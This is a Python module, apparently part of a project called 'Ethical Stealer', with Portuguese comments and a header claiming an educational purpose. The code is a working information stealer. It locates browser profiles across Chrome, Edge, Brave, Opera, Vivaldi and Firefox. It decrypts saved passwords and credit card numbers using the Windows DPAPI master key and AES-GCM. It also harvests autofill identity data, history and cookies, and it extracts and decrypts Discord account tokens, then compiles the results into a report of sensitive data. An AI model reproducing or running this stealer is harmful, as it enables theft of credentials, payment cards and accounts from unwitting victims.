"""
Ethical Stealer - Coletor de Dados do Navegador
================================================
Coleta histórico, cookies, senhas salvas e tokens do navegador.
Apenas para fins educacionais - demonstra armazenamento de dados do navegador.
"""

import os
import sqlite3
import shutil
import json
import base64
import re
from typing import Dict, Any, List
from datetime import datetime
from pathlib import Path
import tempfile

# Tentar importar bibliotecas de criptografia
try:
    from Crypto.Cipher import AES
    CRYPTO_AVAILABLE = True
except ImportError:
    try:
        from Cryptodome.Cipher import AES
        CRYPTO_AVAILABLE = True
    except ImportError:
        CRYPTO_AVAILABLE = False

try:
    import win32crypt
    WIN32CRYPT_AVAILABLE = True
except ImportError:
    WIN32CRYPT_AVAILABLE = False


BROWSER_PATHS = {
    "chrome": {
        "windows": os.path.join(os.environ.get("LOCALAPPDATA", ""), "Google", "Chrome", "User Data"),
        "linux": os.path.expanduser("~/.config/google-chrome"),
        "darwin": os.path.expanduser("~/Library/Application Support/Google/Chrome")
    },
    "firefox": {
        "windows": os.path.join(os.environ.get("APPDATA", ""), "Mozilla", "Firefox", "Profiles"),
        "linux": os.path.expanduser("~/.mozilla/firefox"),
        "darwin": os.path.expanduser("~/Library/Application Support/Firefox/Profiles")
    },
    "edge": {
        "windows": os.path.join(os.environ.get("LOCALAPPDATA", ""), "Microsoft", "Edge", "User Data"),
        "linux": os.path.expanduser("~/.config/microsoft-edge"),
        "darwin": os.path.expanduser("~/Library/Application Support/Microsoft Edge")
    },
    "brave": {
        "windows": os.path.join(os.environ.get("LOCALAPPDATA", ""), "BraveSoftware", "Brave-Browser", "User Data"),
        "linux": os.path.expanduser("~/.config/BraveSoftware/Brave-Browser"),
        "darwin": os.path.expanduser("~/Library/Application Support/BraveSoftware/Brave-Browser")
    },
    "opera": {
        "windows": os.path.join(os.environ.get("APPDATA", ""), "Opera Software", "Opera Stable"),
        "linux": os.path.expanduser("~/.config/opera"),
        "darwin": os.path.expanduser("~/Library/Application Support/com.operasoftware.Opera")
    },
    "operagx": {
        "windows": os.path.join(os.environ.get("APPDATA", ""), "Opera Software", "Opera GX Stable"),
        "linux": os.path.expanduser("~/.config/opera-gx"),
        "darwin": os.path.expanduser("~/Library/Application Support/com.operasoftware.OperaGX")
    },
    "vivaldi": {
        "windows": os.path.join(os.environ.get("LOCALAPPDATA", ""), "Vivaldi", "User Data"),
        "linux": os.path.expanduser("~/.config/vivaldi"),
        "darwin": os.path.expanduser("~/Library/Application Support/Vivaldi")
    }
}

# Paths para tokens do Discord
DISCORD_PATHS = {
    "discord": os.path.join(os.environ.get("APPDATA", ""), "discord", "Local Storage", "leveldb"),
    "discord_canary": os.path.join(os.environ.get("APPDATA", ""), "discordcanary", "Local Storage", "leveldb"),
    "discord_ptb": os.path.join(os.environ.get("APPDATA", ""), "discordptb", "Local Storage", "leveldb"),
}


class BrowserCollector:
    """Coleta dados de vários navegadores."""
    
    def __init__(self):
        self.data = {}
        self.os_type = self._get_os_type()
        self.master_key = None
    
    def _get_os_type(self) -> str:
        """Determina o sistema operacional atual."""
        import platform
        system = platform.system().lower()
        if system == "darwin":
            return "darwin"
        elif system == "linux":
            return "linux"
        return "windows"
    
    def collect(self) -> Dict[str, Any]:
        """Executa todos os métodos de coleta do navegador."""
        self.data = {
            "timestamp": datetime.now().isoformat(),
            "browsers": {},
            "discord_tokens": [],
            "passwords": [],
            "credit_cards": [],
            "autofill": []
        }
        
        for browser_name in BROWSER_PATHS.keys():
            browser_data = self._collect_browser(browser_name)
            if browser_data:
                self.data["browsers"][browser_name] = browser_data
        
        # Coletar tokens do Discord
        self.data["discord_tokens"] = self._get_discord_tokens()
        
        return self.data
    
    def _get_master_key(self, browser_path: str) -> bytes:
        """Obtém a master key para descriptografar dados do Chromium."""
        if self.os_type != "windows" or not WIN32CRYPT_AVAILABLE:
            return None
        
        try:
            local_state_path = os.path.join(browser_path, "Local State")
            if not os.path.exists(local_state_path):
                return None
            
            with open(local_state_path, "r", encoding="utf-8") as f:
                local_state = json.load(f)
            
            encrypted_key = base64.b64decode(local_state["os_crypt"]["encrypted_key"])
            encrypted_key = encrypted_key[5:]  # Remove "DPAPI" prefix
            
            master_key = win32crypt.CryptUnprotectData(encrypted_key, None, None, None, 0)[1]
            return master_key
        except Exception as e:
            return None
    
    def _decrypt_password(self, encrypted_password: bytes, master_key: bytes) -> str:
        """Descriptografa senha do navegador Chromium."""
        if not encrypted_password:
            return ""
        
        try:
            # Chromium v80+ usa AES-GCM
            if encrypted_password[:3] == b'v10' or encrypted_password[:3] == b'v11':
                if not CRYPTO_AVAILABLE or not master_key:
                    return "[Criptografado - instale pycryptodome]"
                
                iv = encrypted_password[3:15]
                payload = encrypted_password[15:]
                cipher = AES.new(master_key, AES.MODE_GCM, iv)
                decrypted = cipher.decrypt(payload)[:-16].decode('utf-8')
                return decrypted
            else:
                # Versões antigas usam DPAPI
                if WIN32CRYPT_AVAILABLE:
                    return win32crypt.CryptUnprotectData(encrypted_password, None, None, None, 0)[1].decode('utf-8')
                return "[Criptografado - apenas Windows]"
        except Exception as e:
            return "[Erro ao descriptografar]"
    
    def _collect_browser(self, browser_name: str) -> Dict[str, Any]:
        """Coleta dados de um navegador específico."""
        browser_path = BROWSER_PATHS.get(browser_name, {}).get(self.os_type)
        
        if not browser_path or not os.path.exists(browser_path):
            return None
        
        # Obter master key para descriptografia
        master_key = self._get_master_key(browser_path)
        
        browser_data = {
            "path": browser_path,
            "history": [],
            "cookies": [],
            "bookmarks": [],
            "passwords": [],
            "credit_cards": [],
            "autofill": [],
            "logins_count": 0
        }
        
        if browser_name in ["chrome", "edge", "brave", "opera", "operagx", "vivaldi"]:
            profiles = self._get_chromium_profiles(browser_path)
            for profile in profiles:
                browser_data["history"].extend(self._get_chromium_history(browser_path, profile))
                browser_data["cookies"].extend(self._get_chromium_cookies(browser_path, profile))
                browser_data["bookmarks"].extend(self._get_chromium_bookmarks(browser_path, profile))
                browser_data["passwords"].extend(self._get_chromium_passwords(browser_path, profile, master_key))
                browser_data["credit_cards"].extend(self._get_chromium_credit_cards(browser_path, profile, master_key))
                browser_data["autofill"].extend(self._get_chromium_autofill(browser_path, profile))
                browser_data["logins_count"] = len(browser_data["passwords"])
                
                # Adicionar às listas globais
                self.data["passwords"].extend(browser_data["passwords"])
                self.data["credit_cards"].extend(browser_data["credit_cards"])
                self.data["autofill"].extend(browser_data["autofill"])
        
        elif browser_name == "firefox":
            profiles = self._get_firefox_profiles(browser_path)
            for profile in profiles:
                browser_data["history"].extend(self._get_firefox_history(profile))
                browser_data["cookies"].extend(self._get_firefox_cookies(profile))
                browser_data["logins_count"] += self._count_firefox_logins(profile)
        
        browser_data["history"] = browser_data["history"][:100]
        browser_data["cookies"] = browser_data["cookies"][:100]
        browser_data["bookmarks"] = browser_data["bookmarks"][:100]
        
        return browser_data if (browser_data["history"] or browser_data["cookies"] or browser_data["passwords"]) else None
    
    def _get_chromium_profiles(self, browser_path: str) -> List[str]:
        """Obtém lista de perfis do navegador Chromium."""
        profiles = ["Default"]
        try:
            for item in os.listdir(browser_path):
                if item.startswith("Profile "):
                    profiles.append(item)
        except:
            pass
        return profiles
    
    def _safe_copy_db(self, db_path: str) -> str:
        """Copia banco de dados para local temporário para evitar problemas de bloqueio."""
        if not os.path.exists(db_path):
            return None
        try:
            temp_path = os.path.join(tempfile.gettempdir(), f"temp_{os.path.basename(db_path)}_{datetime.now().timestamp()}")
            shutil.copy2(db_path, temp_path)
            return temp_path
        except:
            return None
    
    def _get_chromium_passwords(self, browser_path: str, profile: str, master_key: bytes) -> List[Dict[str, str]]:
        """Extrai senhas salvas do navegador Chromium."""
        passwords = []
        login_path = os.path.join(browser_path, profile, "Login Data")
        temp_path = self._safe_copy_db(login_path)
        
        if not temp_path:
            return passwords
        
        try:
            conn = sqlite3.connect(temp_path)
            cursor = conn.cursor()
            cursor.execute("""
                SELECT origin_url, username_value, password_value, date_created
                FROM logins
                WHERE username_value != '' OR password_value != ''
            """)
            
            for row in cursor.fetchall():
                url = row[0]
                username = row[1]
                encrypted_password = row[2]
                
                password = self._decrypt_password(encrypted_password, master_key)
                
                if username or password:
                    passwords.append({
                        "url": url,
                        "username": username,
                        "password": password,
                        "browser": profile
                    })
            
            conn.close()
        except Exception as e:
            pass
        finally:
            try:
                os.remove(temp_path)
            except:
                pass
        
        return passwords
    
    def _get_chromium_credit_cards(self, browser_path: str, profile: str, master_key: bytes) -> List[Dict[str, str]]:
        """Extrai cartões de crédito salvos do navegador Chromium."""
        cards = []
        web_data_path = os.path.join(browser_path, profile, "Web Data")
        temp_path = self._safe_copy_db(web_data_path)
        
        if not temp_path:
            return cards
        
        try:
            conn = sqlite3.connect(temp_path)
            cursor = conn.cursor()
            cursor.execute("""
                SELECT name_on_card, card_number_encrypted, expiration_month, expiration_year
                FROM credit_cards
            """)
            
            for row in cursor.fetchall():
                name = row[0]
                encrypted_number = row[1]
                exp_month = row[2]
                exp_year = row[3]
                
                card_number = self._decrypt_password(encrypted_number, master_key) if encrypted_number else ""
                
                if name or card_number:
                    cards.append({
                        "name": name,
                        "number": card_number,
                        "expiry": f"{exp_month}/{exp_year}",
                        "browser": profile
                    })
            
            conn.close()
        except Exception as e:
            pass
        finally:
            try:
                os.remove(temp_path)
            except:
                pass
        
        return cards
    
    def _get_chromium_autofill(self, browser_path: str, profile: str) -> List[Dict[str, str]]:
        """Extrai dados de preenchimento automático do navegador Chromium."""
        autofill = []
        web_data_path = os.path.join(browser_path, profile, "Web Data")
        temp_path = self._safe_copy_db(web_data_path)
        
        if not temp_path:
            return autofill
        
        try:
            conn = sqlite3.connect(temp_path)
            cursor = conn.cursor()
            cursor.execute("""
                SELECT name, value, count
                FROM autofill
                ORDER BY count DESC
                LIMIT 100
            """)
            
            for row in cursor.fetchall():
                autofill.append({
                    "field": row[0],
                    "value": row[1],
                    "count": row[2]
                })
            
            conn.close()
        except Exception as e:
            pass
        finally:
            try:
                os.remove(temp_path)
            except:
                pass
        
        return autofill
    
    def _get_chromium_history(self, browser_path: str, profile: str) -> List[Dict[str, str]]:
        """Obtém histórico de navegação do navegador Chromium."""
        history = []
        history_path = os.path.join(browser_path, profile, "History")
        temp_path = self._safe_copy_db(history_path)
        
        if not temp_path:
            return history
        
        try:
            conn = sqlite3.connect(temp_path)
            cursor = conn.cursor()
            cursor.execute("""
                SELECT url, title, visit_count, datetime(last_visit_time/1000000-11644473600, 'unixepoch')
                FROM urls ORDER BY last_visit_time DESC LIMIT 100
            """)
            
            for row in cursor.fetchall():
                history.append({
                    "url": row[0],
                    "title": row[1] or "Sem Título",
                    "visits": row[2],
                    "last_visit": row[3]
                })
            
            conn.close()
        except Exception as e:
            pass
        finally:
            try:
                os.remove(temp_path)
            except:
                pass
        
        return history
    
    def _get_chromium_cookies(self, browser_path: str, profile: str) -> List[Dict[str, str]]:
        """Obtém cookies do navegador Chromium."""
        cookies = []
        cookies_path = os.path.join(browser_path, profile, "Network", "Cookies")
        
        if not os.path.exists(cookies_path):
            cookies_path = os.path.join(browser_path, profile, "Cookies")
        
        temp_path = self._safe_copy_db(cookies_path)
        
        if not temp_path:
            return cookies
        
        try:
            conn = sqlite3.connect(temp_path)
            cursor = conn.cursor()
            cursor.execute("""
                SELECT host_key, name, path, datetime(expires_utc/1000000-11644473600, 'unixepoch'),
                       is_secure, is_httponly
                FROM cookies LIMIT 100
            """)
            
            for row in cursor.fetchall():
                cookies.append({
                    "domain": row[0],
                    "name": row[1],
                    "path": row[2],
                    "expires": row[3],
                    "secure": bool(row[4]),
                    "httponly": bool(row[5])
                })
            
            conn.close()
        except:
            pass
        finally:
            try:
                os.remove(temp_path)
            except:
                pass
        
        return cookies
    
    def _get_chromium_bookmarks(self, browser_path: str, profile: str) -> List[Dict[str, str]]:
        """Obtém favoritos do navegador Chromium."""
        bookmarks = []
        bookmarks_path = os.path.join(browser_path, profile, "Bookmarks")
        
        if not os.path.exists(bookmarks_path):
            return bookmarks
        
        try:
            with open(bookmarks_path, 'r', encoding='utf-8') as f:
                data = json.load(f)
            
            def extract_bookmarks(node):
                if node.get('type') == 'url':
                    bookmarks.append({
                        "name": node.get('name', 'Sem Nome'),
                        "url": node.get('url', '')
                    })
                elif 'children' in node:
                    for child in node['children']:
                        extract_bookmarks(child)
            
            for root_name in ['bookmark_bar', 'other', 'synced']:
                root = data.get('roots', {}).get(root_name, {})
                extract_bookmarks(root)
        except:
            pass
        
        return bookmarks[:100]
    
    def _get_discord_tokens(self) -> List[Dict[str, str]]:
        """Extrai tokens do Discord de vários locais."""
        tokens = []
        
        # Paths do Discord (Windows)
        roaming = os.environ.get("APPDATA", "")
        local = os.environ.get("LOCALAPPDATA", "")
        
        discord_paths = {
            "Discord": os.path.join(roaming, "discord"),
            "Discord Canary": os.path.join(roaming, "discordcanary"),
            "Discord PTB": os.path.join(roaming, "discordptb"),
            "Discord Development": os.path.join(roaming, "discorddevelopment"),
            "Lightcord": os.path.join(roaming, "Lightcord"),
            "Chrome": os.path.join(local, "Google", "Chrome", "User Data"),
            "Chrome Beta": os.path.join(local, "Google", "Chrome Beta", "User Data"),
            "Chrome SxS": os.path.join(local, "Google", "Chrome SxS", "User Data"),
            "Edge": os.path.join(local, "Microsoft", "Edge", "User Data"),
            "Brave": os.path.join(local, "BraveSoftware", "Brave-Browser", "User Data"),
            "Opera": os.path.join(roaming, "Opera Software", "Opera Stable"),
            "Opera GX": os.path.join(roaming, "Opera Software", "Opera GX Stable"),
            "Vivaldi": os.path.join(local, "Vivaldi", "User Data"),
            "Yandex": os.path.join(local, "Yandex", "YandexBrowser", "User Data"),
        }
        
        # Regex patterns para tokens
        # Token normal: começa com letras/números, tem 24-26 chars, ponto, 6 chars, ponto, 27-38 chars
        token_patterns = [
            r'[\w-]{24,26}\.[\w-]{6}\.[\w-]{25,110}',  # Token padrão
            r'mfa\.[\w-]{84,}',  # MFA token
            r'dQw4w9WgXcQ:[^\"]*',  # Encrypted token marker
        ]
        
        # Também procurar por tokens criptografados
        encrypted_pattern = r'dQw4w9WgXcQ:[^"]*'
        
        for source, base_path in discord_paths.items():
            if not os.path.exists(base_path):
                continue
            
            # Determinar pasta leveldb
            leveldb_paths = []
            
            if "discord" in source.lower() or "lightcord" in source.lower():
                leveldb_path = os.path.join(base_path, "Local Storage", "leveldb")
                if os.path.exists(leveldb_path):
                    leveldb_paths.append(leveldb_path)
            else:
                # Navegadores - verificar Default e outros perfis
                for profile in ["Default", "Profile 1", "Profile 2", "Profile 3"]:
                    leveldb_path = os.path.join(base_path, profile, "Local Storage", "leveldb")
                    if os.path.exists(leveldb_path):
                        leveldb_paths.append(leveldb_path)
            
            for leveldb_path in leveldb_paths:
                try:
                    for filename in os.listdir(leveldb_path):
                        if not filename.endswith(('.log', '.ldb')):
                            continue
                        
                        filepath = os.path.join(leveldb_path, filename)
                        
                        try:
                            # Ler arquivo em modo binário para pegar todos os dados
                            with open(filepath, 'rb') as f:
                                content = f.read().decode('utf-8', errors='ignore')
                            
                            # Procurar tokens normais
                            for pattern in token_patterns:
                                matches = re.findall(pattern, content)
                                for match in matches:
                                    # Validar se parece um token real
                                    if self._is_valid_token(match):
                                        if match not in [t['token'] for t in tokens]:
                                            token_type = "MFA" if match.startswith("mfa.") else "Normal"
                                            if match.startswith("dQw4w9WgXcQ:"):
                                                token_type = "Criptografado"
                                                # Tentar descriptografar
                                                decrypted = self._decrypt_discord_token(match, base_path)
                                                if decrypted:
                                                    match = decrypted
                                                    token_type = "Descriptografado"
                                            
                                            tokens.append({
                                                "token": match,
                                                "source": source,
                                                "type": token_type
                                            })
                        except Exception as e:
                            continue
                except Exception as e:
                    continue
        
        return tokens
    
    def _is_valid_token(self, token: str) -> bool:
        """Verifica se o token parece válido."""
        if not token:
            return False
        
        # Tokens criptografados
        if token.startswith("dQw4w9WgXcQ:"):
            return True
        
        # MFA tokens
        if token.startswith("mfa."):
            return len(token) > 80
        
        # Tokens normais devem ter formato específico
        parts = token.split('.')
        if len(parts) != 3:
            return False
        
        # Primeira parte deve ter 24-26 caracteres
        if not (18 <= len(parts[0]) <= 30):
            return False
        
        # Segunda parte deve ter 6 caracteres
        if not (4 <= len(parts[1]) <= 10):
            return False
        
        # Terceira parte deve ter 27+ caracteres
        if len(parts[2]) < 20:
            return False
        
        return True
    
    def _decrypt_discord_token(self, encrypted_token: str, discord_path: str) -> str:
        """Tenta descriptografar token do Discord."""
        if not CRYPTO_AVAILABLE:
            return None
        
        try:
            # Remover prefixo
            encrypted_token = encrypted_token.replace("dQw4w9WgXcQ:", "")
            
            # Decodificar base64
            encrypted_data = base64.b64decode(encrypted_token)
            
            # Obter master key do Discord
            local_state_path = os.path.join(discord_path, "Local State")
            if not os.path.exists(local_state_path):
                return None
            
            with open(local_state_path, 'r', encoding='utf-8') as f:
                local_state = json.load(f)
            
            master_key_encrypted = base64.b64decode(local_state['os_crypt']['encrypted_key'])
            master_key_encrypted = master_key_encrypted[5:]  # Remove "DPAPI"
            
            if WIN32CRYPT_AVAILABLE:
                master_key = win32crypt.CryptUnprotectData(master_key_encrypted, None, None, None, 0)[1]
                
                # Descriptografar token
                iv = encrypted_data[3:15]
                payload = encrypted_data[15:]
                
                cipher = AES.new(master_key, AES.MODE_GCM, iv)
                decrypted = cipher.decrypt(payload)[:-16].decode('utf-8')
                
                return decrypted
        except Exception as e:
            pass
        
        return None
    
    def _get_firefox_profiles(self, profiles_path: str) -> List[str]:
        """Obtém caminhos de perfis do Firefox."""
        profiles = []
        try:
            for item in os.listdir(profiles_path):
                profile_path = os.path.join(profiles_path, item)
                if os.path.isdir(profile_path) and (item.endswith('.default') or 'default' in item.lower()):
                    profiles.append(profile_path)
        except:
            pass
        return profiles
    
    def _get_firefox_history(self, profile_path: str) -> List[Dict[str, str]]:
        """Obtém histórico de navegação do Firefox."""
        history = []
        places_path = os.path.join(profile_path, "places.sqlite")
        temp_path = self._safe_copy_db(places_path)
        
        if not temp_path:
            return history
        
        try:
            conn = sqlite3.connect(temp_path)
            cursor = conn.cursor()
            cursor.execute("""
                SELECT p.url, p.title, p.visit_count, datetime(v.visit_date/1000000, 'unixepoch')
                FROM moz_places p
                JOIN moz_historyvisits v ON p.id = v.place_id
                ORDER BY v.visit_date DESC LIMIT 100
            """)
            
            for row in cursor.fetchall():
                history.append({
                    "url": row[0],
                    "title": row[1] or "Sem Título",
                    "visits": row[2],
                    "last_visit": row[3]
                })
            
            conn.close()
        except:
            pass
        finally:
            try:
                os.remove(temp_path)
            except:
                pass
        
        return history
    
    def _get_firefox_cookies(self, profile_path: str) -> List[Dict[str, str]]:
        """Obtém cookies do Firefox."""
        cookies = []
        cookies_path = os.path.join(profile_path, "cookies.sqlite")
        temp_path = self._safe_copy_db(cookies_path)
        
        if not temp_path:
            return cookies
        
        try:
            conn = sqlite3.connect(temp_path)
            cursor = conn.cursor()
            cursor.execute("""
                SELECT host, name, path, datetime(expiry, 'unixepoch'), isSecure, isHttpOnly
                FROM moz_cookies LIMIT 100
            """)
            
            for row in cursor.fetchall():
                cookies.append({
                    "domain": row[0],
                    "name": row[1],
                    "path": row[2],
                    "expires": row[3],
                    "secure": bool(row[4]),
                    "httponly": bool(row[5])
                })
            
            conn.close()
        except:
            pass
        finally:
            try:
                os.remove(temp_path)
            except:
                pass
        
        return cookies
    
    def _count_firefox_logins(self, profile_path: str) -> int:
        """Conta logins salvos no Firefox."""
        logins_path = os.path.join(profile_path, "logins.json")
        
        if not os.path.exists(logins_path):
            return 0
        
        try:
            with open(logins_path, 'r', encoding='utf-8') as f:
                data = json.load(f)
                return len(data.get('logins', []))
        except:
            return 0
    
    def to_text(self) -> str:
        """Converte dados coletados em texto formatado."""
        if not self.data:
            self.collect()
        
        lines = [
            "=" * 50,
            "DADOS DO NAVEGADOR",
            "=" * 50,
            f"Coletado em: {self.data['timestamp']}",
            ""
        ]
        
        for browser_name, browser_data in self.data.get("browsers", {}).items():
            lines.extend([
                f"\n{'='*20} {browser_name.upper()} {'='*20}",
                f"Caminho: {browser_data.get('path', 'N/A')}",
                f"Logins Salvos: {browser_data.get('logins_count', 0)}",
            ])
            
            if browser_data.get("history"):
                lines.append("\n--- Histórico Recente ---")
                for item in browser_data["history"][:20]:
                    lines.append(f"  [{item['last_visit']}] {item['title'][:50]}")
                    lines.append(f"    URL: {item['url'][:80]}")
            
            if browser_data.get("bookmarks"):
                lines.append(f"\n--- Favoritos ({len(browser_data['bookmarks'])}) ---")
                for item in browser_data["bookmarks"][:10]:
                    lines.append(f"  {item['name'][:40]}: {item['url'][:60]}")
            
            if browser_data.get("cookies"):
                lines.append(f"\n--- Cookies ({len(browser_data['cookies'])}) ---")
                domains = list(set(c['domain'] for c in browser_data['cookies']))
                lines.append(f"  Domínios únicos: {', '.join(domains[:10])}")
        
        if not self.data.get("browsers"):
            lines.append("Nenhum dado de navegador encontrado.")
        
        lines.append("")
        return "\n".join(lines)
    
    def to_sensitive_text(self) -> str:
        """Retorna apenas dados sensíveis em texto formatado."""
        if not self.data:
            self.collect()
        
        lines = [
            "=" * 60,
            "DADOS SENSÍVEIS EXTRAÍDOS",
            "=" * 60,
            f"Coletado em: {self.data['timestamp']}",
            ""
        ]
        
        # Senhas
        if self.data.get("passwords"):
            lines.extend([
                "",
                "=" * 40,
                "🔐 SENHAS SALVAS",
                "=" * 40,
            ])
            for pwd in self.data["passwords"]:
                lines.extend([
                    f"URL: {pwd['url']}",
                    f"Usuário: {pwd['username']}",
                    f"Senha: {pwd['password']}",
                    "-" * 30
                ])
        
        # Cartões de Crédito
        if self.data.get("credit_cards"):
            lines.extend([
                "",
                "=" * 40,
                "💳 CARTÕES DE CRÉDITO",
                "=" * 40,
            ])
            for card in self.data["credit_cards"]:
                lines.extend([
                    f"Nome: {card['name']}",
                    f"Número: {card['number']}",
                    f"Validade: {card['expiry']}",
                    "-" * 30
                ])
        
        # Tokens Discord
        if self.data.get("discord_tokens"):
            lines.extend([
                "",
                "=" * 40,
                "🎮 TOKENS DISCORD",
                "=" * 40,
            ])
            for token in self.data["discord_tokens"]:
                lines.extend([
                    f"Token: {token['token']}",
                    f"Fonte: {token['source']}",
                    f"Tipo: {token['type']}",
                    "-" * 30
                ])
        
        # Autofill (dados importantes)
        if self.data.get("autofill"):
            important_fields = ['email', 'phone', 'address', 'name', 'cpf', 'rg', 'tel', 'endereco', 'cep']
            important_autofill = [
                a for a in self.data["autofill"]
                if any(field in a['field'].lower() for field in important_fields)
            ]
            
            if important_autofill:
                lines.extend([
                    "",
                    "=" * 40,
                    "📝 DADOS DE PREENCHIMENTO AUTOMÁTICO",
                    "=" * 40,
                ])
                for auto in important_autofill[:30]:
                    lines.append(f"{auto['field']}: {auto['value']}")
        
        if len(lines) <= 6:
            lines.append("\nNenhum dado sensível encontrado.")
        
        lines.extend([
            "",
            "=" * 60,
            "FIM DOS DADOS SENSÍVEIS",
            "=" * 60,
        ])
        
        return "\n".join(lines)


def collect_browser() -> BrowserCollector:
    """Função de conveniência para coletar dados do navegador."""
    collector = BrowserCollector()
    collector.collect()
    return collector
